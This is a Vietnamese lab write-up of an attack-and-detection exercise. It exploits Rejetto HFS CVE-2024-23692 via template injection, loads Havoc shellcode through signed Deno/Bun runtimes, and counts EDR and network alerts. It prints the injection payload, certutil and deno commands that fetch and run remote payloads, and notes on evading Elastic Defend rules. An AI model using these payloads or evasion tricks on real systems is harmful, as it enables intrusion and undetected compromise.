# Kịch bản 7 — Từ Metasploit/meterpreter đến BYOSI (Bun) rồi C2 Havoc

Tài liệu này kể lại **quá trình làm** Kịch bản 7 (27/12/2026), không chỉ kết quả cuối: bắt đầu bằng msf/meterpreter, bỏ vì quá "bẩn"; tự viết PoC SSTI; thử Deno; cuối cùng dùng Bun (BYOSI) nạp Demon shellcode và mở C2 Havoc. Số liệu chính lấy từ [evidence/s7-findings.md](evidence/s7-findings.md) và [evidence/s7-elastic-evasion.md](evidence/s7-elastic-evasion.md); một số chi tiết v0 (phân bổ alert theo vòng, QPjCeaSE/HwlrPHpjVfLW, certutil, pipe xnfpta) lấy từ truy vấn ES ngày 27/12 (index `.ds-logs-endpoint.alerts-*`, host `desktop-a0iftcs`) — không nằm trong evidence tĩnh, nhưng tổng 147/265/95/10 khớp evidence. Giờ ghi theo UTC, riêng mốc trên UI Elastic ghi kèm +07.

Cửa sổ đo chính là **12:20–12:55Z**; các lần thử msf trước (03–07Z), PoC `--ps` (10:30–11:00Z) và Deno (11:28Z) nằm ngoài cửa sổ. Khi đọc các con số "cả ngày" phải nhớ chúng gồm nhiều vòng, không phải một lần chạy sạch.

| Vòng | Runtime / payload | Thay đổi | Dấu vết EDR chính |
|---|---|---|---|
| v0 | msf `rejetto_hfs_rce_cve_2024_23692` + meterpreter | dùng msf để chứng minh khai thác | 147 Critical lúc 13:57 +07; 95 Unbacked Shellcode/ngày |
| v1 | PoC SSTI tay (Python), `cmd /c` | 1 GET = 1 lệnh; bỏ PowerShell; thêm `{.break.}`; captureExec | 1 alert PowerShell 12:33:58; 7 lần tải stage do thiếu break |
| v2 | Deno (ký số) + `loader.js` | BYOSI: FFI nạp shellcode | 7 lần chạy → 7 alert `Suspicious JavaScript Execution via Deno` |
| v3 | Bun 1.5.0 + `bun_loader.js`, ở `C:\Program Files\Bun` | `bun:ffi`, Program Files | signed-module hết; memory signature vẫn báo |

## Dòng thời gian ngày 27/12 (UTC)

| Giờ | Việc | Ý nghĩa |
|---|---|---|
| 03:35–03:48 | msf `QPjCeaSE.exe`, rồi `getsystem` | v0 bắt đầu sinh alert |
| 06:40–07:01 | msf `HwlrPHpjVfLW.exe` | v0; UI Elastic 147 Critical lúc 13:57 +07 |
| 10:30–11:00 | thử `--ps` | 35 alert PowerShell; ngoài cửa sổ |
| 11:16–11:31 | stage lặp + Deno | 14 cmd + 7 deno; 7 alert Deno lúc 11:28:50–11:28:57Z |
| 12:26:53 | request exploit đầu tiên chạy được | tải `stage.bat` |
| 12:33:58 | `--ps` lần cuối | 1 alert PowerShell; chuyển mặc định `cmd /c` |
| 12:34:34 | request tải `stage.bat` | còn ghi 7 lần lặp |
| 12:34:53 | Bun lần 1, từ `C:\Users\windows` | signed-module + memory signature |
| 12:39:39 | Bun lần 2, từ `C:\Program Files\Bun` | signed-module hết; memory còn |
| 12:51:46 | Bun lần 3, từ Program Files | thêm callback + stack trailing bytes |

Ba con số dễ nhầm: **147** là số alert Critical trên UI lúc 13:57 +07 (khi đó chỉ vòng msf đã xảy ra); **265** là tổng cả ngày gồm mọi vòng; **7 alert/5 rule** là của cửa sổ 12:20–12:55Z. Deno 7 alert (11:28Z) nằm ngoài cửa sổ.

## v0 — Metasploit + meterpreter: chạy được nhưng "bẩn"

Module `rejetto_hfs_rce_cve_2024_23692` khai thác HFS rồi dùng meterpreter. Alert endpoint trên host ghi nhận hai tệp payload: **10:35 +07** `QPjCeaSE.exe` và **13:40 +07** `HwlrPHpjVfLW.exe`. Command line cho thấy `cmd.exe` chạy `certutil -urlcache -f http://172.22.72.179:8080/tgBVL0u_gsJDt37790_ngw %TEMP%\HwlrPHpjVfLW.exe`, rồi `start /B` tệp đó. Tệp nằm trong `C:\Users\windows\AppData\Local\Temp\`, không có chữ ký số.

Khi payload vào bộ nhớ, Defend sinh `Shellcode Injection` (memory threat) và lặp lại `Unbacked Shellcode from Unsigned Module`. Đây là dấu hiệu nạp kiểu **reflective**: shellcode không thuộc module hợp lệ (unbacked), module chạy không có chữ ký. Lần thử `getsystem` để lại dấu vết rất đặc trưng: **10:48 +07**, `cmd.exe /c echo xnfpta > \\.\pipe\xnfpta` (cha `services.exe`) → rule `Privilege Escalation via Named Pipe Impersonation`.

Trên UI Elastic, **13:57 +07 hiển thị 147 alert Critical**. Cả ngày 27/12 host có **265 alert endpoint**: 95 `Unbacked Shellcode from Unsigned Module`, 36 `Suspicious PowerShell Execution`, 28 `Windows API via a CallBack Function`, 10 `Windows.Trojan.Generic`, 10 `Windows.Trojan.Metasploit`, 8 `Library Loaded via a CallBack Function`, 8 `Shellcode API behavior from a signed module`, 7 `Shellcode Fluctuation via CallBack`, 7 `Suspicious JavaScript Execution via Deno`, …

Con số cả ngày **gồm các vòng sau**, không chỉ msf:

- v0 (msf) đóng góp 95 Unbacked, 10 Metasploit, 6 `Suspicious Executable File Creation`, 6 `Suspicious Memory Protection Change via VirtualProtect`, 4 `Shellcode Behavior from Unusual Memory`, 1 Named Pipe Impersonation, …
- 36 `Suspicious PowerShell Execution` là các lần thử `--ps` của PoC (35 alert trước 12:00Z, thêm 1 lúc 12:33:58Z).
- 28 `Windows API via a CallBack Function`, 7 `Shellcode Fluctuation via CallBack` và 7 `Suspicious JavaScript Execution via Deno` đến từ vòng Deno (11:28Z).
- 10 `Windows.Trojan.Generic` = 7 alert Deno + 3 alert Bun.

Vì sao bỏ msf? Ba lý do, theo đúng thứ tự quan trọng:

1. **Nhiều artifact**: tệp `.exe` ngẫu nhiên trong Temp, `certutil` tải payload, `getsystem` qua named pipe, unbacked shellcode. Mỗi bước là một cụm alert — 147 Critical đủ để nhấn chìm 22 alert CVE và 3 alert C2 của cả kịch bản.
2. **Mất BYOSI**: meterpreter/loader không có chữ ký số, nên câu chuyện quay về "EDR bắt malware", không còn là "runtime hợp pháp bị lợi dụng".
3. **Che mất câu chuyện**: chuỗi HFS SSTI → stage → C2 không còn là trục chính để SOC hunt; khó tách phần mạng ra để kể. Tệp chạy trong Temp cũng không cho thấy mối liên hệ trực tiếp với HFS.

## v1 — PoC SSTI viết tay: bỏ PowerShell, thêm `{.break.}`, sửa captureExec

PoC theo [verylazytech/CVE-2024-23692](scripts/hfs_cve2024_23692.py) dùng hai tham số: `search` (chứa template) và `cmd` (chuỗi lệnh). Chuỗi `search` mặc định:

    search=%25xxx%25url%25:%password%}{.exec|{.?cmd.}|timeout=15|out=abc.}{.break.}

`%25` → `%` kích hoạt symbol `%url%`; `:%password%}` thoát escape để chèn macro; `{.exec|{.?cmd.}...}` lấy lệnh từ tham số `cmd`.

- **Bỏ `powershell -enc`, dùng plain `cmd /c`.** Chế độ `--ps` (giữ để đối chiếu) chạy `powershell -enc "echo [S]; whoami; echo [S]"` và tạo alert `Suspicious PowerShell Execution` lúc **12:33:58Z**, alert PowerShell duy nhất trong cửa sổ đo. Plain `cmd /c` ít noise hơn, đồng thời để lệnh nằm nguyên trong query string `cmd=` để `zeek.http` và SOC đọc được; `-enc` thì che lệnh bằng base64 và thêm một alert EDR.
- **Phải thêm `{.break.}`.** HFS xử lý template lặp lại sau macro: thiếu `{.break.}` thì một request có thể chạy lệnh nhiều lần. Đo được **7 lần tải `stage.bat`** (ở 12:29:57 và 12:34:34); cửa sổ 15 phút 11:16–11:31Z có **14 `cmd.exe` + 7 `deno.exe`** do stage cũ chạy lặp. Sau khi thêm `{.break.}`: 1 request = 1 tiến trình.
- **Phải dùng nhánh captureExec.** Mẫu cũ `{.exec|{.?cmd.}.}` fail khi lệnh có dấu chấm (`stage.bat`, `curl.exe`, `http://…`): HFS coi cả chuỗi là tệp cần mở và gọi ShellExecute. Chuyển sang `{.exec|{.?cmd.}|timeout=15|out=abc.}` (out=abc) thì lệnh có dấu chấm chạy được. `--show` giữ khối RESULT/`{.^abc.}` để in output nhưng **thiếu `{.break.}`** nên chạy lặp — chỉ dùng cho lệnh vô hại.

Các mốc còn lại: request exploit đầu tiên chạy được **12:26:53Z**; loạt thử 12:29:20–12:30:08Z; lần `--ps` 12:33:58Z; request tải `stage.bat` 12:34:34Z. Mốc thời gian của v1 và v2 đan xen: PoC được sửa xuyên suốt, Deno đã chạy thử 11:28Z, bản PoC cuối dùng cho Bun từ 12:34Z.

## v2 — BYOSI Deno: 7 lần chạy, 7 alert

Deno là runtime có chữ ký số; [deno_loader.js](scripts/deno_loader.js) dùng cùng ý tưởng FFI: `Deno.dlopen` kernel32/msvcrt → `VirtualAllocExNuma` RWX → `memcpy` shellcode → gọi qua `EnumUILanguagesW`. Nhưng rule `Suspicious JavaScript Execution via Deno` (**ff18d24b…**) nhắm `deno.exe`/chữ ký Deno Land và command line chứa `*http*` (hoặc `*eval(*`, `*javascript*import*`), kèm action `kill_process`.

- Sysmon: **7** tiến trình `deno.exe` lúc **11:28:44.006–11:28:56.313Z**, command line `"C:\Users\windows\deno.exe" run --allow-net --allow-ffi http://192.168.100.1:8080/loader.js`.
- Elastic Defend: **7** alert, 11:28:50.662–11:28:56.968Z, `event.type: ["info","allowed"]` (detect, không chặn) — vẫn bị ghi nhận.
- Cùng lúc 11:28Z, Deno còn sinh 28 `Windows API via a CallBack Function`, 7 `Shellcode API behavior from a signed module`, 7 `Library Loaded via a CallBack Function`, 7 `Shellcode Fluctuation via CallBack`. 7 lần chạy này khớp 7 lần tải stage khi chưa có `{.break.}`.

Kết luận của vòng này: BYOSI không có nghĩa "ký số là qua"; rule nhắm đúng tên tiến trình và command line vẫn bắt. Chuyển sang **Bun** vì repo không có rule Windows tương đương cho Bun (và Bun vẫn là binary ký số).

## v3 — Bun (bun:ffi) + Program Files: chỉ tránh được nhóm rule theo chữ ký/vị trí

Bun v1.5.0 (162.563.160 B, Authenticode O=Codeblog CORP, DigiCert) chạy 3 lần:

   12:34:53  "C:\Users\windows\bun.exe"  run "C:\Users\windows\bun_loader.js"
   12:39:39  "C:\Program Files\Bun\bun.exe"  run "C:\Users\windows\bun_loader.js"
   12:51:46  "C:\Program Files\Bun\bun.exe"  run "C:\Users\windows\bun_loader.js"

[bun_loader.js](scripts/bun_loader.js) nạp Demon: `fetch` `demon.x64.bin` (101.375 B, SHA256 `cc34518e…`) → `bun:ffi` `dlopen` kernel32/msvcrt → `VirtualAllocExNuma` `MEM_COMMIT|MEM_RESERVE` + `PAGE_EXECUTE_READWRITE` → `memcpy` → gọi shellcode qua callback `EnumUILanguagesW` → `setInterval` giữ tiến trình sống. Kết quả: **3 session Havoc `bun.exe`**.

Diễn biến rule trong cửa sổ:

| Giờ (UTC) | Rule | Kết quả |
|---|---|---|
| 12:33:58 | Suspicious PowerShell Execution | 1 alert từ `--ps`; bỏ PowerShell → không tái diễn |
| 12:34:58 | Shellcode API behavior from a signed module (**947ad28a…**) | bun.exe ở `C:\Users\windows`; chuyển sang Program Files thì **hết** ở lần 12:39 |
| 12:35:01, 12:39:45, 12:51:49 | Windows.Trojan.Generic (**9997489c…**, memory_signature) | **vẫn báo**; `event.type: ["info","start","allowed"]` — detect, không chặn |
| 12:51:47 | Library Loaded via a CallBack Function (**fae9f554…**) | chưa né |
| 12:51:47 | Execution from Suspicious Stack Trailing Bytes (**0a26ccb6…**) | chưa né |

Rule signed-module loại trừ `protection_provenance_path` dưới `c:\program files\*`; vì vậy `bun.exe` ở `C:\Program Files\Bun` làm alert signed-module 12:34:58 biến mất. **Nhưng token của HFS không elevated, không ghi được Program Files** — muốn đặt Bun vào đó phải có admin/pre-install. Đây là giả định phải nói rõ: đường msf/PoC không tự mang lại quyền đó. Còn memory signature `Windows.Trojan.Generic` là quét shellcode trong RAM, báo 3 lần, và lần 12:51 sinh thêm hai rule hành vi callback/stack.

## Kết quả cuối (cửa sổ 12:20–12:55Z)

- **Suricata**: **193** alert — 22 `ET WEB_SPECIFIC_APPS Rejetto HTTP File Server Template Injection (CVE-2024-23692)`, 3 `ET ATTACK_RESPONSE Havoc/Sliver Framework TLS Certificate Observed` (12:34:59, 12:39:43, 12:51:48), 22 Rejetto response, 52 SimpleHTTP banner, 49 curl UA, …
- **Zeek**: **74** `zeek.http` (22 request exploit), **74** `zeek.file`, **54** kết nối `.130→.100.1` (52×8080, 2×443), 3 `zeek.ssl`.
- **Host**: **138** Sysmon process create (86 cmd, 49 curl, 3 bun); **7** alert Elastic Defend / **5** rule.
- **C2**: **3** session Havoc (`bun.exe`); `Get-NetTCPConnection` → `192.168.100.130:53370 → 192.168.100.1:443 ESTABLISHED`.
- **Discovery/exfil chưa chạy** — kịch bản dừng ở session C2.
- Deno (ngoài cửa sổ): 7 `deno.exe` + 7 alert lúc 11:28:44–11:28:57Z.

## Bài học

- **Lớp mạng độc lập với agent.** Phát hiện khai thác (22 alert ET CVE-2024-23692) và kênh C2 (3 alert chứng chỉ Havoc TLS) đều đến từ Suricata/Zeek, có PCAP qua `suricata.capture_file`; không cần agent trên nạn nhân. Ngược lại, 265 alert endpoint cả ngày **không** nằm trong SO Alerts page (base filter `tags:alert`) — phải Hunt `event.module: endpoint and event.kind: alert`.
- **EDR thật không bị "qua mặt".** BYOSI chỉ đổi tiến trình/chữ ký module; hành vi và bộ nhớ vẫn bị bắt. `Windows.Trojan.Generic` là memory signature trên shellcode Demon, và hai rule callback/stack xuất hiện ở lần 12:51. C2 vẫn ESTABLISHED vì lab để malware mode `detect` — không phải vì né được EDR.
- **Đã né được 3 thứ**: bỏ PowerShell (plain `cmd /c`), Deno → Bun, đặt bun.exe dưới Program Files (nhờ ngoại lệ `c:\program files\*`, cần admin). **Không né được 2 nhóm**: memory signature (`Windows.Trojan.Generic`) và hai rule hành vi callback/stack.
- **Hướng tiếp (chưa làm)**: Demon build có sleep obfuscation (Ekko/Foliage/Zilean); đổi API gọi shellcode khỏi callback `EnumUILanguagesW`; hoặc chấp nhận alert detect và giữ điểm mạnh "lớp mạng độc lập với agent". Cũng cần nói rõ giới hạn WSL NAT (source `192.168.100.1`) và việc số liệu có các lần thử/sửa PoC.

## Số liệu và nguồn

| Số liệu | Nguồn |
|---|---|
| 147 Critical (13:57 +07); 265 alert endpoint cả ngày; 95/36/28/10/10/8/8/7/7 | [s7-elastic-evasion.md](evidence/s7-elastic-evasion.md) "Lưu ý #0"; [s7-findings.md](evidence/s7-findings.md) §8 |
| 7 lần tải stage.bat (12:29:57, 12:34:34); 15' 11:16–11:31Z: 14 cmd + 7 deno | [s7-findings.md](evidence/s7-findings.md) §2.2 |
| 12:33:58 PowerShell; 7 alert/5 rule; rule.id 947ad28a, 9997489c, fae9f554, 0a26ccb6 | s7-findings §5; s7-elastic-evasion §1 |
| Deno 7 run 11:28:44–56Z; 7 alert 11:28:50–57Z (ff18d24b) | s7-findings §8; s7-elastic-evasion §1 |
| Bun 3 lần (12:34:53, 12:39:39, 12:51:46); 3 session Havoc | s7-findings §4, §3 |
| 193 Suricata; 22 CVE; 3 Havoc TLS; 74 http; 74 file; 54 conn; 138 Sysmon; ESTABLISHED | s7-findings §1–§4 |
| Chi tiết v0 (QPjCeaSE/HwlrPHpjVfLW, certutil, pipe xnfpta) và phân bổ 36 PS / 28 callback / 10 Generic theo vòng | Alert endpoint ngày 27/12, host `desktop-a0iftcs` (ES index `.ds-logs-endpoint.alerts-*`); tổng khớp evidence |

- Báo cáo: [readme.md](readme.md) §8–§9; [doc-4.7.md](doc-4.7.md) §4.7.4.
- Script: [hfs_cve2024_23692.py](scripts/hfs_cve2024_23692.py), [deno_loader.js](scripts/deno_loader.js), [bun_loader.js](scripts/bun_loader.js).
- Lịch sử tài liệu S7: commit `7e477c4`, `40d1b8a`, `4ba60ef`, `216b1c9`.
